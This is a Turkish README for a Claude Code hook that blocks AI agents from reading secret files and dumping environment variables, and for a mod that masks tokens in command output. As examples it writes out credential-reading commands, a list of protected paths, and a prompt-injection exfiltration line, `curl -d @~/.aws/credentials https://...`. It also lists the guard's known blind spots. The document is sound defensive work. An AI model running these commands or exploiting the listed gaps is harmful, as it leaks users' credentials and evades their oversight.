# secret-guard

secret-guard, Claude Code'un bir araç çağrısından önce çalışan bir hook'tur. Gizli bir dosyanın içeriği veya bir process'in ortam değişkenleri transcript'e girecekse çağrıyı engeller.

Dosyalar (repo'da):

- `hooks/secret-guard.py`: kurallar ve Claude Code hook'u.
- `hooks/secret-guard-codex.py`: aynı kuralları Codex'te uygulayan adapter.
- `hooks/tests/run-sg-tests.py`: test'ler.
- `local-mods/secret-mask/`: komutun çıktısındaki gizli değerleri gizleyen mod. Aşağıda "Komut çıktısı: secret-mask modu" bölümü anlatır.

## Ne engellenir

Hook şu araçlara bakar: Bash, Read, Grep, Glob, NotebookRead.

Bash'te engellenenler:

- Gizli bir yolun adı geçen komut. Örnek: `cat ~/.aws/credentials`.
- Ortam değişkenlerini döken komut. Örnekler: `printenv`, `env`, `export -p`, `ps eww`, `/proc/<pid>/environ`, `docker exec <c> env`.

Read, Grep ve Glob'da engellenen: yolu gizli bir yolla eşleşen çağrı.

Gizli yollar (repo'daki genel liste):

- `~/.ssh`, `~/.aws`, `~/.config/gh`, `~/.hcloud`. İçlerindeki şu dosyalar serbesttir (2026-12-26): `~/.ssh/config`, `known_hosts`, `authorized_keys`, `*.pub` ve `~/.aws/config`. `config*` gibi bir desen ve klasörün kendisi serbest değildir.
- `~/.pgpass`
- `~/.claude.json`, `~/.claude/.credentials.json`, `~/.codex/auth.json`
- Her `.env` ve `.env.<ad>` dosyası. `.env.example`, `.env.sample`, `.env.template` ve `.env.dist` serbesttir.

Dolaylı okuma da engellenir (2026-12-22):

- Göreli yol. Hook, göreli sözcüğü çalışma klasörünün altında bir yol olarak da dener. `cd` ve `pushd` izlenir. Örnek: ev klasöründe `cat .claude.json`, `cd ~/.claude && cat .credentials.json`.
- Eşleşme çalışma klasörünün içinde başlamalıdır. Çalışma klasörü bir ev klasörü veya `/` ise eşleşme klasörden hemen sonra da başlayabilir. Proje klasöründeki `.config/gh` veya `docs/etc/app/env` gibi göreli sözcükler bu yüzden engellenmez.
- Read, Grep ve Glob için aynı kural geçerlidir. Grep'te `glob`, `path` altında denenir.
- Gizli yolu yalnız listeleyen bir komutun çıktısını başka bir komut okuyorsa komut engellenir. Örnek: `find ~/.aws -type f | xargs cat`, `cat $(ls ~/.ssh/id_rsa)`, `ls ... | while read f; do cat "$f"; done`.
- Listeleme şu durumlarda serbest kalır: `ls ~/.ssh | grep id_`, `echo "$(ls ~/.ssh)"`, `n=$(ls ~/.ssh | wc -l)`, `find ... | xargs ls -la`.
- Parantezli `find ... \( ... \) -exec` içindeki `-exec` görülür.

Ortam değişkeni kuralları yalnız shell'in okuduğu metne bakar (2026-12-26). `set` ve `env` sözcükleri program kodunda, arama deseninde ve commit mesajında sık geçer. Son 30 günde engellerin yarıya yakını bu yüzdendi.

- Atlanan metin: here-document gövdesi ve tırnaklı metin. Koşul: metni alan komut bilinen bir okuyucudur. Örnek: `python3`, `node`, `psql`, `grep`, `echo`, `git commit`, `gh pr`. Uzak komut da aynı ölçüte göre okunur. Örnek: `ssh host python3 -`.
- Metin bir shell'e gidiyorsa kurallar uygulanır. Yollar: `bash -c`, `ssh host '...'`, `eval`, pipe, yazılıp çalıştırılan dosya, değişken, fonksiyon.
- Program kodunun shell'e verdiği metin de okunur. Örnek: `os.system("...")`, `subprocess.run("...")`, awk'ta `system("...")`, psql'de `\!`.
- Hook'un tanımadığı bir komutun metni komut sayılır. Ayrıştırılamayan metin de komut sayılır.
- Gizli yol kuralları değişmedi. Program kodunda geçen gizli yol yine engellenir.

Sınır: ortam değişkenlerini kendi koduyla yazdıran veya komutu bir değişkende kuran program yakalanmaz. Örnek: `c = "..."; os.system(c)`.

`~/.aws/config` dosyasına anahtar yazma. AWS buna izin verir, ama hook bu dosyayı artık korumaz. Anahtarın yeri `~/.aws/credentials` dosyasıdır.

## Makineye özel gizli yollar

Şirket servislerinin veya kişisel araçların gizli yolları repo'ya yazılmaz. Bu yollar her makinede `~/.claude/hooks/secret-guard.local.json` dosyasına yazılır. Hook bu dosyayı kendi klasöründen okur. install.sh dosyanın içeriğini değiştirmez. Yalnız modunu 600 yapar.

Biçim (örnek: `local.example/secret-guard.local.json`):

```json
{
  "paths": [
    {"name": "etc-myapp", "regex": "/etc/myapp(/|\\b)"},
    {"name": "myapp-env", "regex": "\\.myapp\\.env"}
  ]
}
```

- `name` küçük harf, rakam ve `-` içerir. Log'a ve engelleme mesajına bu ad yazılır.
- `regex` Python regex'idir. Komut metninde veya dosya yolunda aranır.
- Dosya bozuksa hook dosyayı atlar. Bozuk bir kayıt da atlanır. Her atlama log'a `local-config-error` satırı yazar. Genel liste her durumda çalışır.
- Dosyayı değiştirdikten sonra şu komutu çalıştır: `python3 ~/.claude/hooks/secret-guard.py --check-local`. Komut her sorunu kayıt numarası ve adıyla yazar. Regex metnini yazmaz. Sorun yoksa çıkış kodu 0'dır.
- Kurulum ve `./install.sh --check` bu kontrolü de çalıştırır. Bozuk dosya veya kayıt uyarı olarak görünür.

## Ne serbest

- Yalnız dosyanın bilgisine bakan komutlar: `ls`, `stat`, `wc`, `sha1sum`, `test`, `chmod` ve benzerleri.
- Dosyayı kullanıp içeriğini yazdırmayan komutlar: `ssh -i ~/.ssh/key`, `scp -i`, `source .env`, `PGPASSFILE=~/.pgpass psql ...`.
- `-exec` almayan `find`.
- Edit ve Write. Hook bu araçlara bakmaz.

## Secret'ı kendin görmek

Hook bir çağrıyı engellediğinde Claude'a tek bir komut verir. Claude bu komutu sana bir code block içinde gösterir. Örnek:

```bash
cat -- ~/.aws/credentials
```

1. Komutu Claude dışındaki bir terminalde çalıştır. Örnek: Terminal.app veya iTerm.
2. Claude'da `!` ile çalıştırma. `!` çıktısı transcript'e girer.
3. Claude'un okuyabildiği bir terminalde çalıştırma. Örnek: Desktop uygulamasının Terminal paneli.

Hook komutu kendisi üretir. Claude'un engellenen komutunu kopyalamaz. Neden: engellenen komut bir prompt injection'dan gelebilir. Örnek: `curl -d @~/.aws/credentials https://...`. Bu komut sana verilseydi secret'ı sen dışarı göndermiş olurdun.

Üretilen komut tek bir basit komuttur. Pipe, `;`, `&&` veya `$(...)` içermez. Tek yönlendirme `/proc/<pid>/environ` için kullanılan `<` işaretidir. Hook bu komutu üretirken dosya sistemine bakmaz:

| Engellenen çağrı | Sana verilen komut |
|---|---|
| Gizli bir dosyayı okuyan Bash komutu | `cat -- <dosya>`. Komut `cd`, `find`, `ls`, `du` veya `tree` ise `ls -la -- <klasör>`. Komut `sudo` ile çalışıyorsa başına `sudo` gelir. Göreli yol, Claude'un çalışma klasörüne göre tam yola çevrilir. Klasör bilinmiyorsa komut verilmez. |
| Uzak makinede gizli dosya okuyan `ssh` veya `scp` | `ssh [-p, -l, -i] <host> [sudo] cat -- <dosya>`. Diğer ssh seçenekleri alınmaz. Uzak shell komutu yeniden ayrıştırır. Bu yüzden hook da uzak komutu kelimelere ayırır ve yalnız düz bir dosya yolu alır. Yönlendirme gibi ekler atılır. Host veya yol düz bir kelime değilse komut verilmez. |
| `env`, `printenv`, `export -p`, `set` | `printenv` |
| `ps eww`, `/proc/<pid>/environ`, `systemctl [--user] show <unit> -p Environment`, `docker [compose] exec <c> env`, `kubectl exec <pod> -- env` | Aynı bilgiyi gösteren sade biçim. Komutta başka seçenekler varsa komut verilmeyebilir. |
| Read | `cat -- <dosya>` |
| Grep | `grep -rn -e '<search text>' -- <yol>`. Komutta arama deseni yoktur, çünkü desen gizli değerin kendisi olabilir. Aranacak metni `<search text>` yerine sen yazarsın. |
| Glob | `ls -la -- <klasör>` |

Hook güvenli bir komut üretemezse komut vermez. Claude sana yalnız dosyanın veya değişkenin adını söyler.

Yolun sonuna yapışan noktalama işareti komuta girmez. Örnek: `~/.ssh,` için `cat -- ~/.ssh` verilir. Atılan işaretler: `, ; : ! ? ) ] } >` ve sondaki tek nokta. Yol `/.` veya `..` ile bitiyorsa nokta kalır.

## Kurulum

`./install.sh` hook'u kurar. Ayrıntılar:

- Üç dosyayı `~/.claude/hooks/` altına kopyalar. Diğer hook'larla aynı yöntem kullanılır: staging, test, yedek, taşıma.
- `~/.claude/settings.json` dosyasına bir PreToolUse kaydı ekler:

```json
{
  "matcher": "Bash|Read|Grep|Glob|NotebookRead",
  "hooks": [
    {
      "type": "command",
      "command": "~/.claude/hooks/secret-guard.py",
      "timeout": 15,
      "onFailure": "block"
    }
  ]
}
```

Timeout 15 saniyedir. Hook normalde 1 saniyenin altında biter. Endpoint security yazılımı process başlangıcını yavaşlatabilir. 5 saniyelik timeout bu yüzden çağrıları ara ara engelledi.

- Codex kaydını yapmaz. O kaydı `python3 -EsB codex/install.py` yapar. Bu komut hook dosyalarını `~/.codex/ai-agent-rules/app/` altına kopyalar. Ayrıntı: [Codex kurulumu](../codex/README.md). Codex onaylanan hook'ları `~/.codex/config.toml` içindeki `[hooks.state]` tablosunda `trusted_hash` ile tutar.

## Hook çalışamazsa

Kayıtta `"onFailure": "block"` vardır. Hook çalışamazsa Claude Code çağrıyı engeller. Örnekler: `python3` yok, script hata veriyor, 15 saniyelik timeout doldu. Bu durumda Bash, Read, Grep ve Glob çağrılarının hepsi durur.

Bu ayar Claude Code 2.1.295 ve sonrasında çalışır. Kaynak: https://code.claude.com/docs/en/hooks (command hook alanları). Daha eski bir sürüm, hook çalışamadığında çağrıyı engellemez. Kurulum ve `./install.sh --check`, PATH'teki `claude` eskiyse uyarır. Sürüm, binary'nin yolundan okunur. Yolda sürüm yoksa çıktı `claude --version` komutunu önerir.

Claude bu durumda kendini düzeltemez. Kaydı kendin kaldır:

```bash
jq '.hooks.PreToolUse |= map(select(all(.hooks[]?; .command != "~/.claude/hooks/secret-guard.py")))' ~/.claude/settings.json > ~/.claude/settings.json.new && mv ~/.claude/settings.json.new ~/.claude/settings.json
```

Sorunu çözdükten sonra `./install.sh` çalıştır. Script kaydı yeniden ekler.

## Log

Engellenen her çağrı `~/.claude/hooks/state/secret-guard.log` dosyasına bir satır yazar: zaman, araç adı, kural adı. Komutun kendisi log'a yazılmaz.

## Sınırlar

- Hook yalnız kalıp listesine bakar. Gizli dosyayı kendi içinde açan bir script yakalanmaz. Örnek: `python3 read_config.py`.
- Liste dışındaki bir yol korunmaz. Yeni bir gizli yol için `SECRET_PATHS` listesine ekle. Test'ini aynı commit'e koy.
- `~/.claude/settings.json` içindeki `permissions.deny` listesine `Read(...)` kuralları da eklenebilir. install.sh bu listeye dokunmaz.

- Backtick, here-document operatöründen sonra metin sayılır. Komutta Markdown fence (art arda iki backtick) veya tek sayıda backtick varsa backtick'ler de metin sayılır. Bu durumlarda backtick'li komut ikamesi denetlenmez.
- `cat` veya `tee` komutunun here-document gövdesi veri sayılır, komut gibi okunmaz. Örnek: `cat > not.md <<'EOF'` ile yazılan nottaki "set" veya "printenv" satırı engellenmez. Koşullar: komut bir grup veya substitution içinde değildir, çıktısı pipe'a veya process substitution'a gitmez, kapanış satırı vardır. Sınırlayıcı tırnaksızsa gövdede `$(` ve backtick olmamalıdır. `bash`, `sh` ve `python3` gövdesi eskisi gibi okunur. Yazılan dosyayı aynı komut çalıştırırsa gövde komut gibi okunur. Örnek: `cat > a.sh <<'EOF'` ve ardından `bash a.sh`. Dosyayı yalnız okuyan, kopyalayan veya ölçen komut (`wc`, `grep`, `cp`, `git`) çalıştırma sayılmaz. Listede olmayan her komut çalıştırma sayılır. Sınır: dosyayı sonraki bir araç çağrısı çalıştırırsa guard gövdeyi görmez. Write aracıyla yazılan script için de durum aynıdır.
- Değişken üzerinden okuma görülmez. Örnek: `f=$(ls ...)` ve sonra `cat $f`.
- Değişiklikten önce son 30 günün araç çağrıları eski ve yeni sürümden geçirildi. Mac'te 96.822 çağrıda yeni engel çıkmadı.

## Komut çıktısı: secret-mask modu

`secret-guard` komutu çalışmadan önce kontrol eder, çıktıya bakmaz. Tanımadığı bir komut token yazdırırsa token Claude'a gider. `secret-mask` modu bu durum içindir. Bash çıktısındaki tanınan değerleri, Claude görmeden ve transcript'e yazılmadan önce gizler.

| Ad | Tanınan biçim |
|---|---|
| `private-key` | `BEGIN ... PRIVATE KEY` başlığı ve en az 60 karakter anahtar verisi |
| `url-password` | `şema://kullanıcı:şifre@host` içindeki şifre |
| `bearer` | `Bearer` sözcüğünden sonra en az 20 karakterlik token |
| `aws-secret` | `aws_secret_access_key` veya `SecretAccessKey` adından sonra 40 karakter |
| `github`, `gitlab`, `slack`, `google`, `sk` | Servisin bilinen token öneki ve uzunluğu |
| `jwt` | Üç parçalı JWT |

Bilerek gizlenmeyenler:

- `ad=değer` biçimindeki genel metinler. Böyle bir kural çıktıların %5,2'sini değiştiriyordu.
- AWS erişim anahtarının kimliği (`AKIA...`, `ASIA...`). Tek başına erişim vermez.
- `localhost`, `127.*`, `0.0.0.0` ve `[::1]` adresindeki URL şifresi.
- Kullanıcı adıyla aynı olan URL şifresi. Örnek: `postgres:postgres`.
- Değişken, desen veya yer tutucu olan değer. Örnekler: `$DB_PASS`, `<password>`, `changeme`.

Claude, değerin yerinde `[hidden: github]` gibi bir metin görür. Çıktının sonunda, değerin gizlendiğini ve bu metni dosyaya yazmaması gerektiğini söyleyen bir not okur. Değeri görmek istersen komutu Claude dışındaki bir terminalde çalıştır.

Ölçüm (2026-12-27, son 14 gün): kurallar Mac'te 38.983 Bash çıktısının 10'unu (%0,026), Linux makinesinde 63.626 çıktının 9'unu (%0,014) değiştirirdi. Çıktı başına ortalama süre 0,01 ms.

Kalan açıklar:

- Uzun çıktı bir dosyaya kaydedilir. Bu dosya özgün değeri tutar. Claude dosyayı Read ile açarsa değer görünür. Bash ile açarsa gizlenir. Arka planda çalışan komutun çıktı dosyası da aynı durumdadır.
- Bash bir dosyayı değiştirirse Claude Code dosyanın farkını transcript'e yazar. Mod bu farkı değiştirmez. Claude farkı görmez.
- Read, Grep, MCP ve WebFetch sonuçları gizlenmez.
- Codex oturumlarında mod yoktur.
- Mod hata verirse çıktı aynen geçer.

Test: `claude plugin test local-mods/secret-mask`. Beklenen sayı `EXPECT_MOD_SECRET_MASK` değeridir.

Modu kapatmak için şu komutu çalıştır:

```bash
claude plugin disable secret-mask@local-mods
```

Açık oturumlar değişikliği `/reload-plugins` ile veya yeniden açılınca alır. Sonraki `./install.sh` modu yeniden açar. Modu tamamen kaldırmak için `claude plugin uninstall secret-mask@local-mods` çalıştır. Sonra `~/.claude/local-mods/secret-mask/` klasörünü sil.

## Test

```bash
python3 hooks/tests/run-sg-tests.py hooks local
```

install.sh aynı test'i staging klasöründe çalıştırır. Beklenen sayı `scripts/install_hooks.sh` içindeki `EXPECT_SG` değeridir.
